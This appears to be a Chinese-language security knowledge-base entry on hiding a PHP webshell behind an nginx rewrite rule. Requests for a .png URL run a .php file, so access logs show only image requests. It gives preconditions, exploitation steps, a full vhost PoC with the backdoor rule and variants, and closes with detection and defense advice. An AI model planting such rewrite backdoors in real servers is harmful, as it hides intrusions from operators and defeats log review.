---
id: web-php-rce-nginx-rewrite-image-suffix-webshell-log-evasion
title: Nginx rewrite 图片后缀伪装的 PHP webshell：访问 .png 内部改写为 .php 执行，访问日志只见图片请求以逃避日志审查
type: scenario
domain: web
path: web/php/rce
technique: nginx-rewrite-image-suffix-webshell
tags:
- rce
- php
- nginx
- rewrite
- webshell
- log-evasion
- backdoor
- masquerade
- config
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1473
  verified_at: '2026-12-21T13:50:44+08:00'
  notes: 已对照原文与截图核对：rewrite last 内部重写、location ~ \.png$ 映射 .php 及逃避日志审查机制一致；已补充 nginx 正则 location 按出现顺序匹配、rewrite location 需置于静态图片正则之前；未在实机复现
url: /docs/web/php/rce/web-php-rce-nginx-rewrite-image-suffix-webshell-log-evasion/
draft: false
kb_aliases:
- nginx rewrite 后门
- rewrite 伪装 webshell
- 图片后缀 webshell
- png 访问 php
- rewrite 逃避日志审查
- nginx 重写规则后门
---

## 一句话结论

已获得服务器/配置写权限后，在 nginx vhost 中加一条 `location ~ \.png$ { rewrite ^/img/test\.png$ /img/test.php last; }`：访问图片后缀 URL `http://domain.com/img/test.png` 会被内部重写到同目录 `img/test.php` 执行（webshell），而访问日志与日志审查里只留下 `.png` 的图片请求，从而逃避按后缀盯 webshell 的日志审查。

## 原理

- **rewrite 内部跳转**：nginx 的 `rewrite ... last` 会改写当前请求 URI 并重新匹配 location；`location ~ \.png$` 配合 `rewrite ^/img/test\.png$ /img/test.php last;` 让 `/img/test.png` 的请求进入 `location ~ \.php$`（`fastcgi_pass 127.0.0.1:9000`）执行 PHP 文件。
- **日志只见图片**：access.log 记录的是客户端原始请求行 `/img/test.png`；响应里才是 PHP 输出（原文演示直接看到 phpinfo() 页面）。任何按 `.php` 后缀筛 webshell/可疑请求的日志审查或 WAF 统计都看不到这次调用。
- **前提**：需要修改 nginx 配置文件并使其生效（原文："修改这些配置文件需要一定的权限"）——常见于拿 shell 后的后门驻留、运维权限滥用或在配置可达的写点写入。
- **与同类手法的区别**：不是「图片马 + 解析漏洞 / AddType 把 png 当 PHP」，webshell 本体就是普通 `.php`；伪装发生在 URL 重写层，对客户端完全透明。
- **原文 vhost 中的其他规则与顺序**：query_string 黑名单 `if ( $query_string ~* ".*[\;'\<\>].*" ){ return 404; }` 只看查询串，不影响本技巧；PHP location 用 `set $fastcgi_script_name2 ...` 支持 PATH_INFO 拆分，`SCRIPT_FILENAME` 由 `$document_root$fastcgi_script_name2` 拼出。注意原文的静态图片规则 `location ~ .*\.(gif|jpg|jpeg|bmp|png|swf|flv|ico)$` 同为正则 location 且会匹配 `.png`，而 nginx 正则 location 按配置出现顺序取首个匹配——新增的 `location ~ \.png$` 必须放在它之前，直接追加在后面会被静态规则抢先匹配而不生效。

## 触发条件

- 攻击者具有 nginx 配置修改权限（或能通过其他写点在 vhost 写入规则）并能 reload/重启 nginx；
- 站点下已放置（或可写）一个 `.php` webshell 文件；
- 站点使用 nginx + PHP-FPM（原文环境：`fastcgi_pass 127.0.0.1:9000`，多域名 vhost 位于 `/usr/local/nginx/vhosts/*.conf`）。

## 利用步骤

1. 在站点目录放置 `img/test.php`（webshell）；
2. 在对应域名的 vhost 增加：
   ```nginx
   location ~ \.png$ {
       rewrite ^/img/test\.png$ /img/test.php last;
   }
   ```
3. reload nginx；
4. 访问 `http://domain.com/img/test.png`，返回 `img/test.php` 的执行结果（原文实测 phpinfo()）；access.log 记一条 `/img/test.png` 200 图片请求。

## PoC

原文 vhost（节选，域名与路径以原文示例为准）：

```nginx
server {
    listen 80;
    server_name mydomain.com;
    root /www/mydomain;
    index index.html index.php;
    if ( $query_string ~* ".*[\;'\<\>].*" ){
        return 404;
    }
    location ~ .*\.(gif|jpg|jpeg|bmp|png|swf|flv|ico)$ {
        expires 30d;
    }
    location ~ .*\.(js|css)?$ {
        expires 7d;
    }
    location ~ \.php$ {
        fastcgi_pass   127.0.0.1:9000;
        fastcgi_index  index.php;
        include        fastcgi_params;
        set $fastcgi_script_name2 $fastcgi_script_name;
        if ($fastcgi_script_name ~ "^(.+\.php)(/.+)$") {
            set $fastcgi_script_name2 $1;
            set $path_info $2;
        }
        fastcgi_param   PATH_INFO $path_info;
        fastcgi_param   SCRIPT_FILENAME   $document_root$fastcgi_script_name2;
        fastcgi_param   SCRIPT_NAME   $fastcgi_script_name2;
    }
}
```

追加的后门 rewrite：

```nginx
location ~ \.png$ {
    rewrite ^/img/test\.png$ /img/test.php last;
}
```

> 注意：nginx 正则 location 按出现顺序匹配，该 rewrite location 需写在上面 `location ~ .*\.(gif|jpg|jpeg|bmp|png|swf|flv|ico)$` 静态规则之前才会命中。

```text
请求：GET /img/test.png HTTP/1.1
效果：实际执行 /www/mydomain/img/test.php（原文截图显示 phpinfo 页面），access.log 记录 /img/test.png
```

## 变体与关联

- 同类「扩展名/解析伪装」：[[web-generic-crlf-htaccess-addtype-png-image-webshell]]（CRLF 写 `.htaccess` 的 AddType 把 png 当 PHP）、[[web-php-rce-twcms-webdir-htaccess-sethandler-jpg-webshell]]、[[web-php-rce-htaccess-cgi-addhandler-bypass-disable-functions]]、[[web-php-rce-htaccess-fcgidwrapper-command-execution]]。
- 隐藏后门类：[[pentest-persistence-apache-mod-lua-hook-hidden-command-backdoor]]（Apache mod_lua 钩子后门）、[[web-php-rce-phpstudy-xmlrpc-accept-charset-backdoor]]。
- 同文章另一手法：[[pentest-initial-access-basic-auth-img-401-phishing-rewrite-image-suffix]]（同一 rewrite 用于把 Basic 认证钓鱼链接伪装成图片后缀）。
- 变体：rewrite 目标换成其他后缀（.jpg/.ico/.css）、正则放宽（`rewrite ^/a/b/(.*)\.png$ /x/$1.php last;`）；反向用于把内部路径藏进静态缓存规则；也可在 Apache 用 RewriteRule 或 Alias/SetHandler 实现同等效果。

## 检测与防御

- **配置/文件完整性**：监控 `nginx.conf`、`vhosts/*.conf` 变更与 `nginx -s reload`；对含 `rewrite ... \.php` 或 `location ~ \.png` 内嵌 rewrite 的配置做审计；配置写权限只给最小运维账号。
- **日志/流量**：图片后缀请求返回 text/html 大响应或 phpinfo 特征；access.log 中图片 URL 的响应大小/Content-Type 与图片不符；`/img/*.png` 出现 POST、带参数访问的大量请求。
- **防御**：禁用「静态资源 location 内跳转到动态脚本」的写法（或做评审）；配合 WAF 检查图片后缀响应的 Content-Type；对站点目录新增 `.php` 文件与配置变更联动告警。
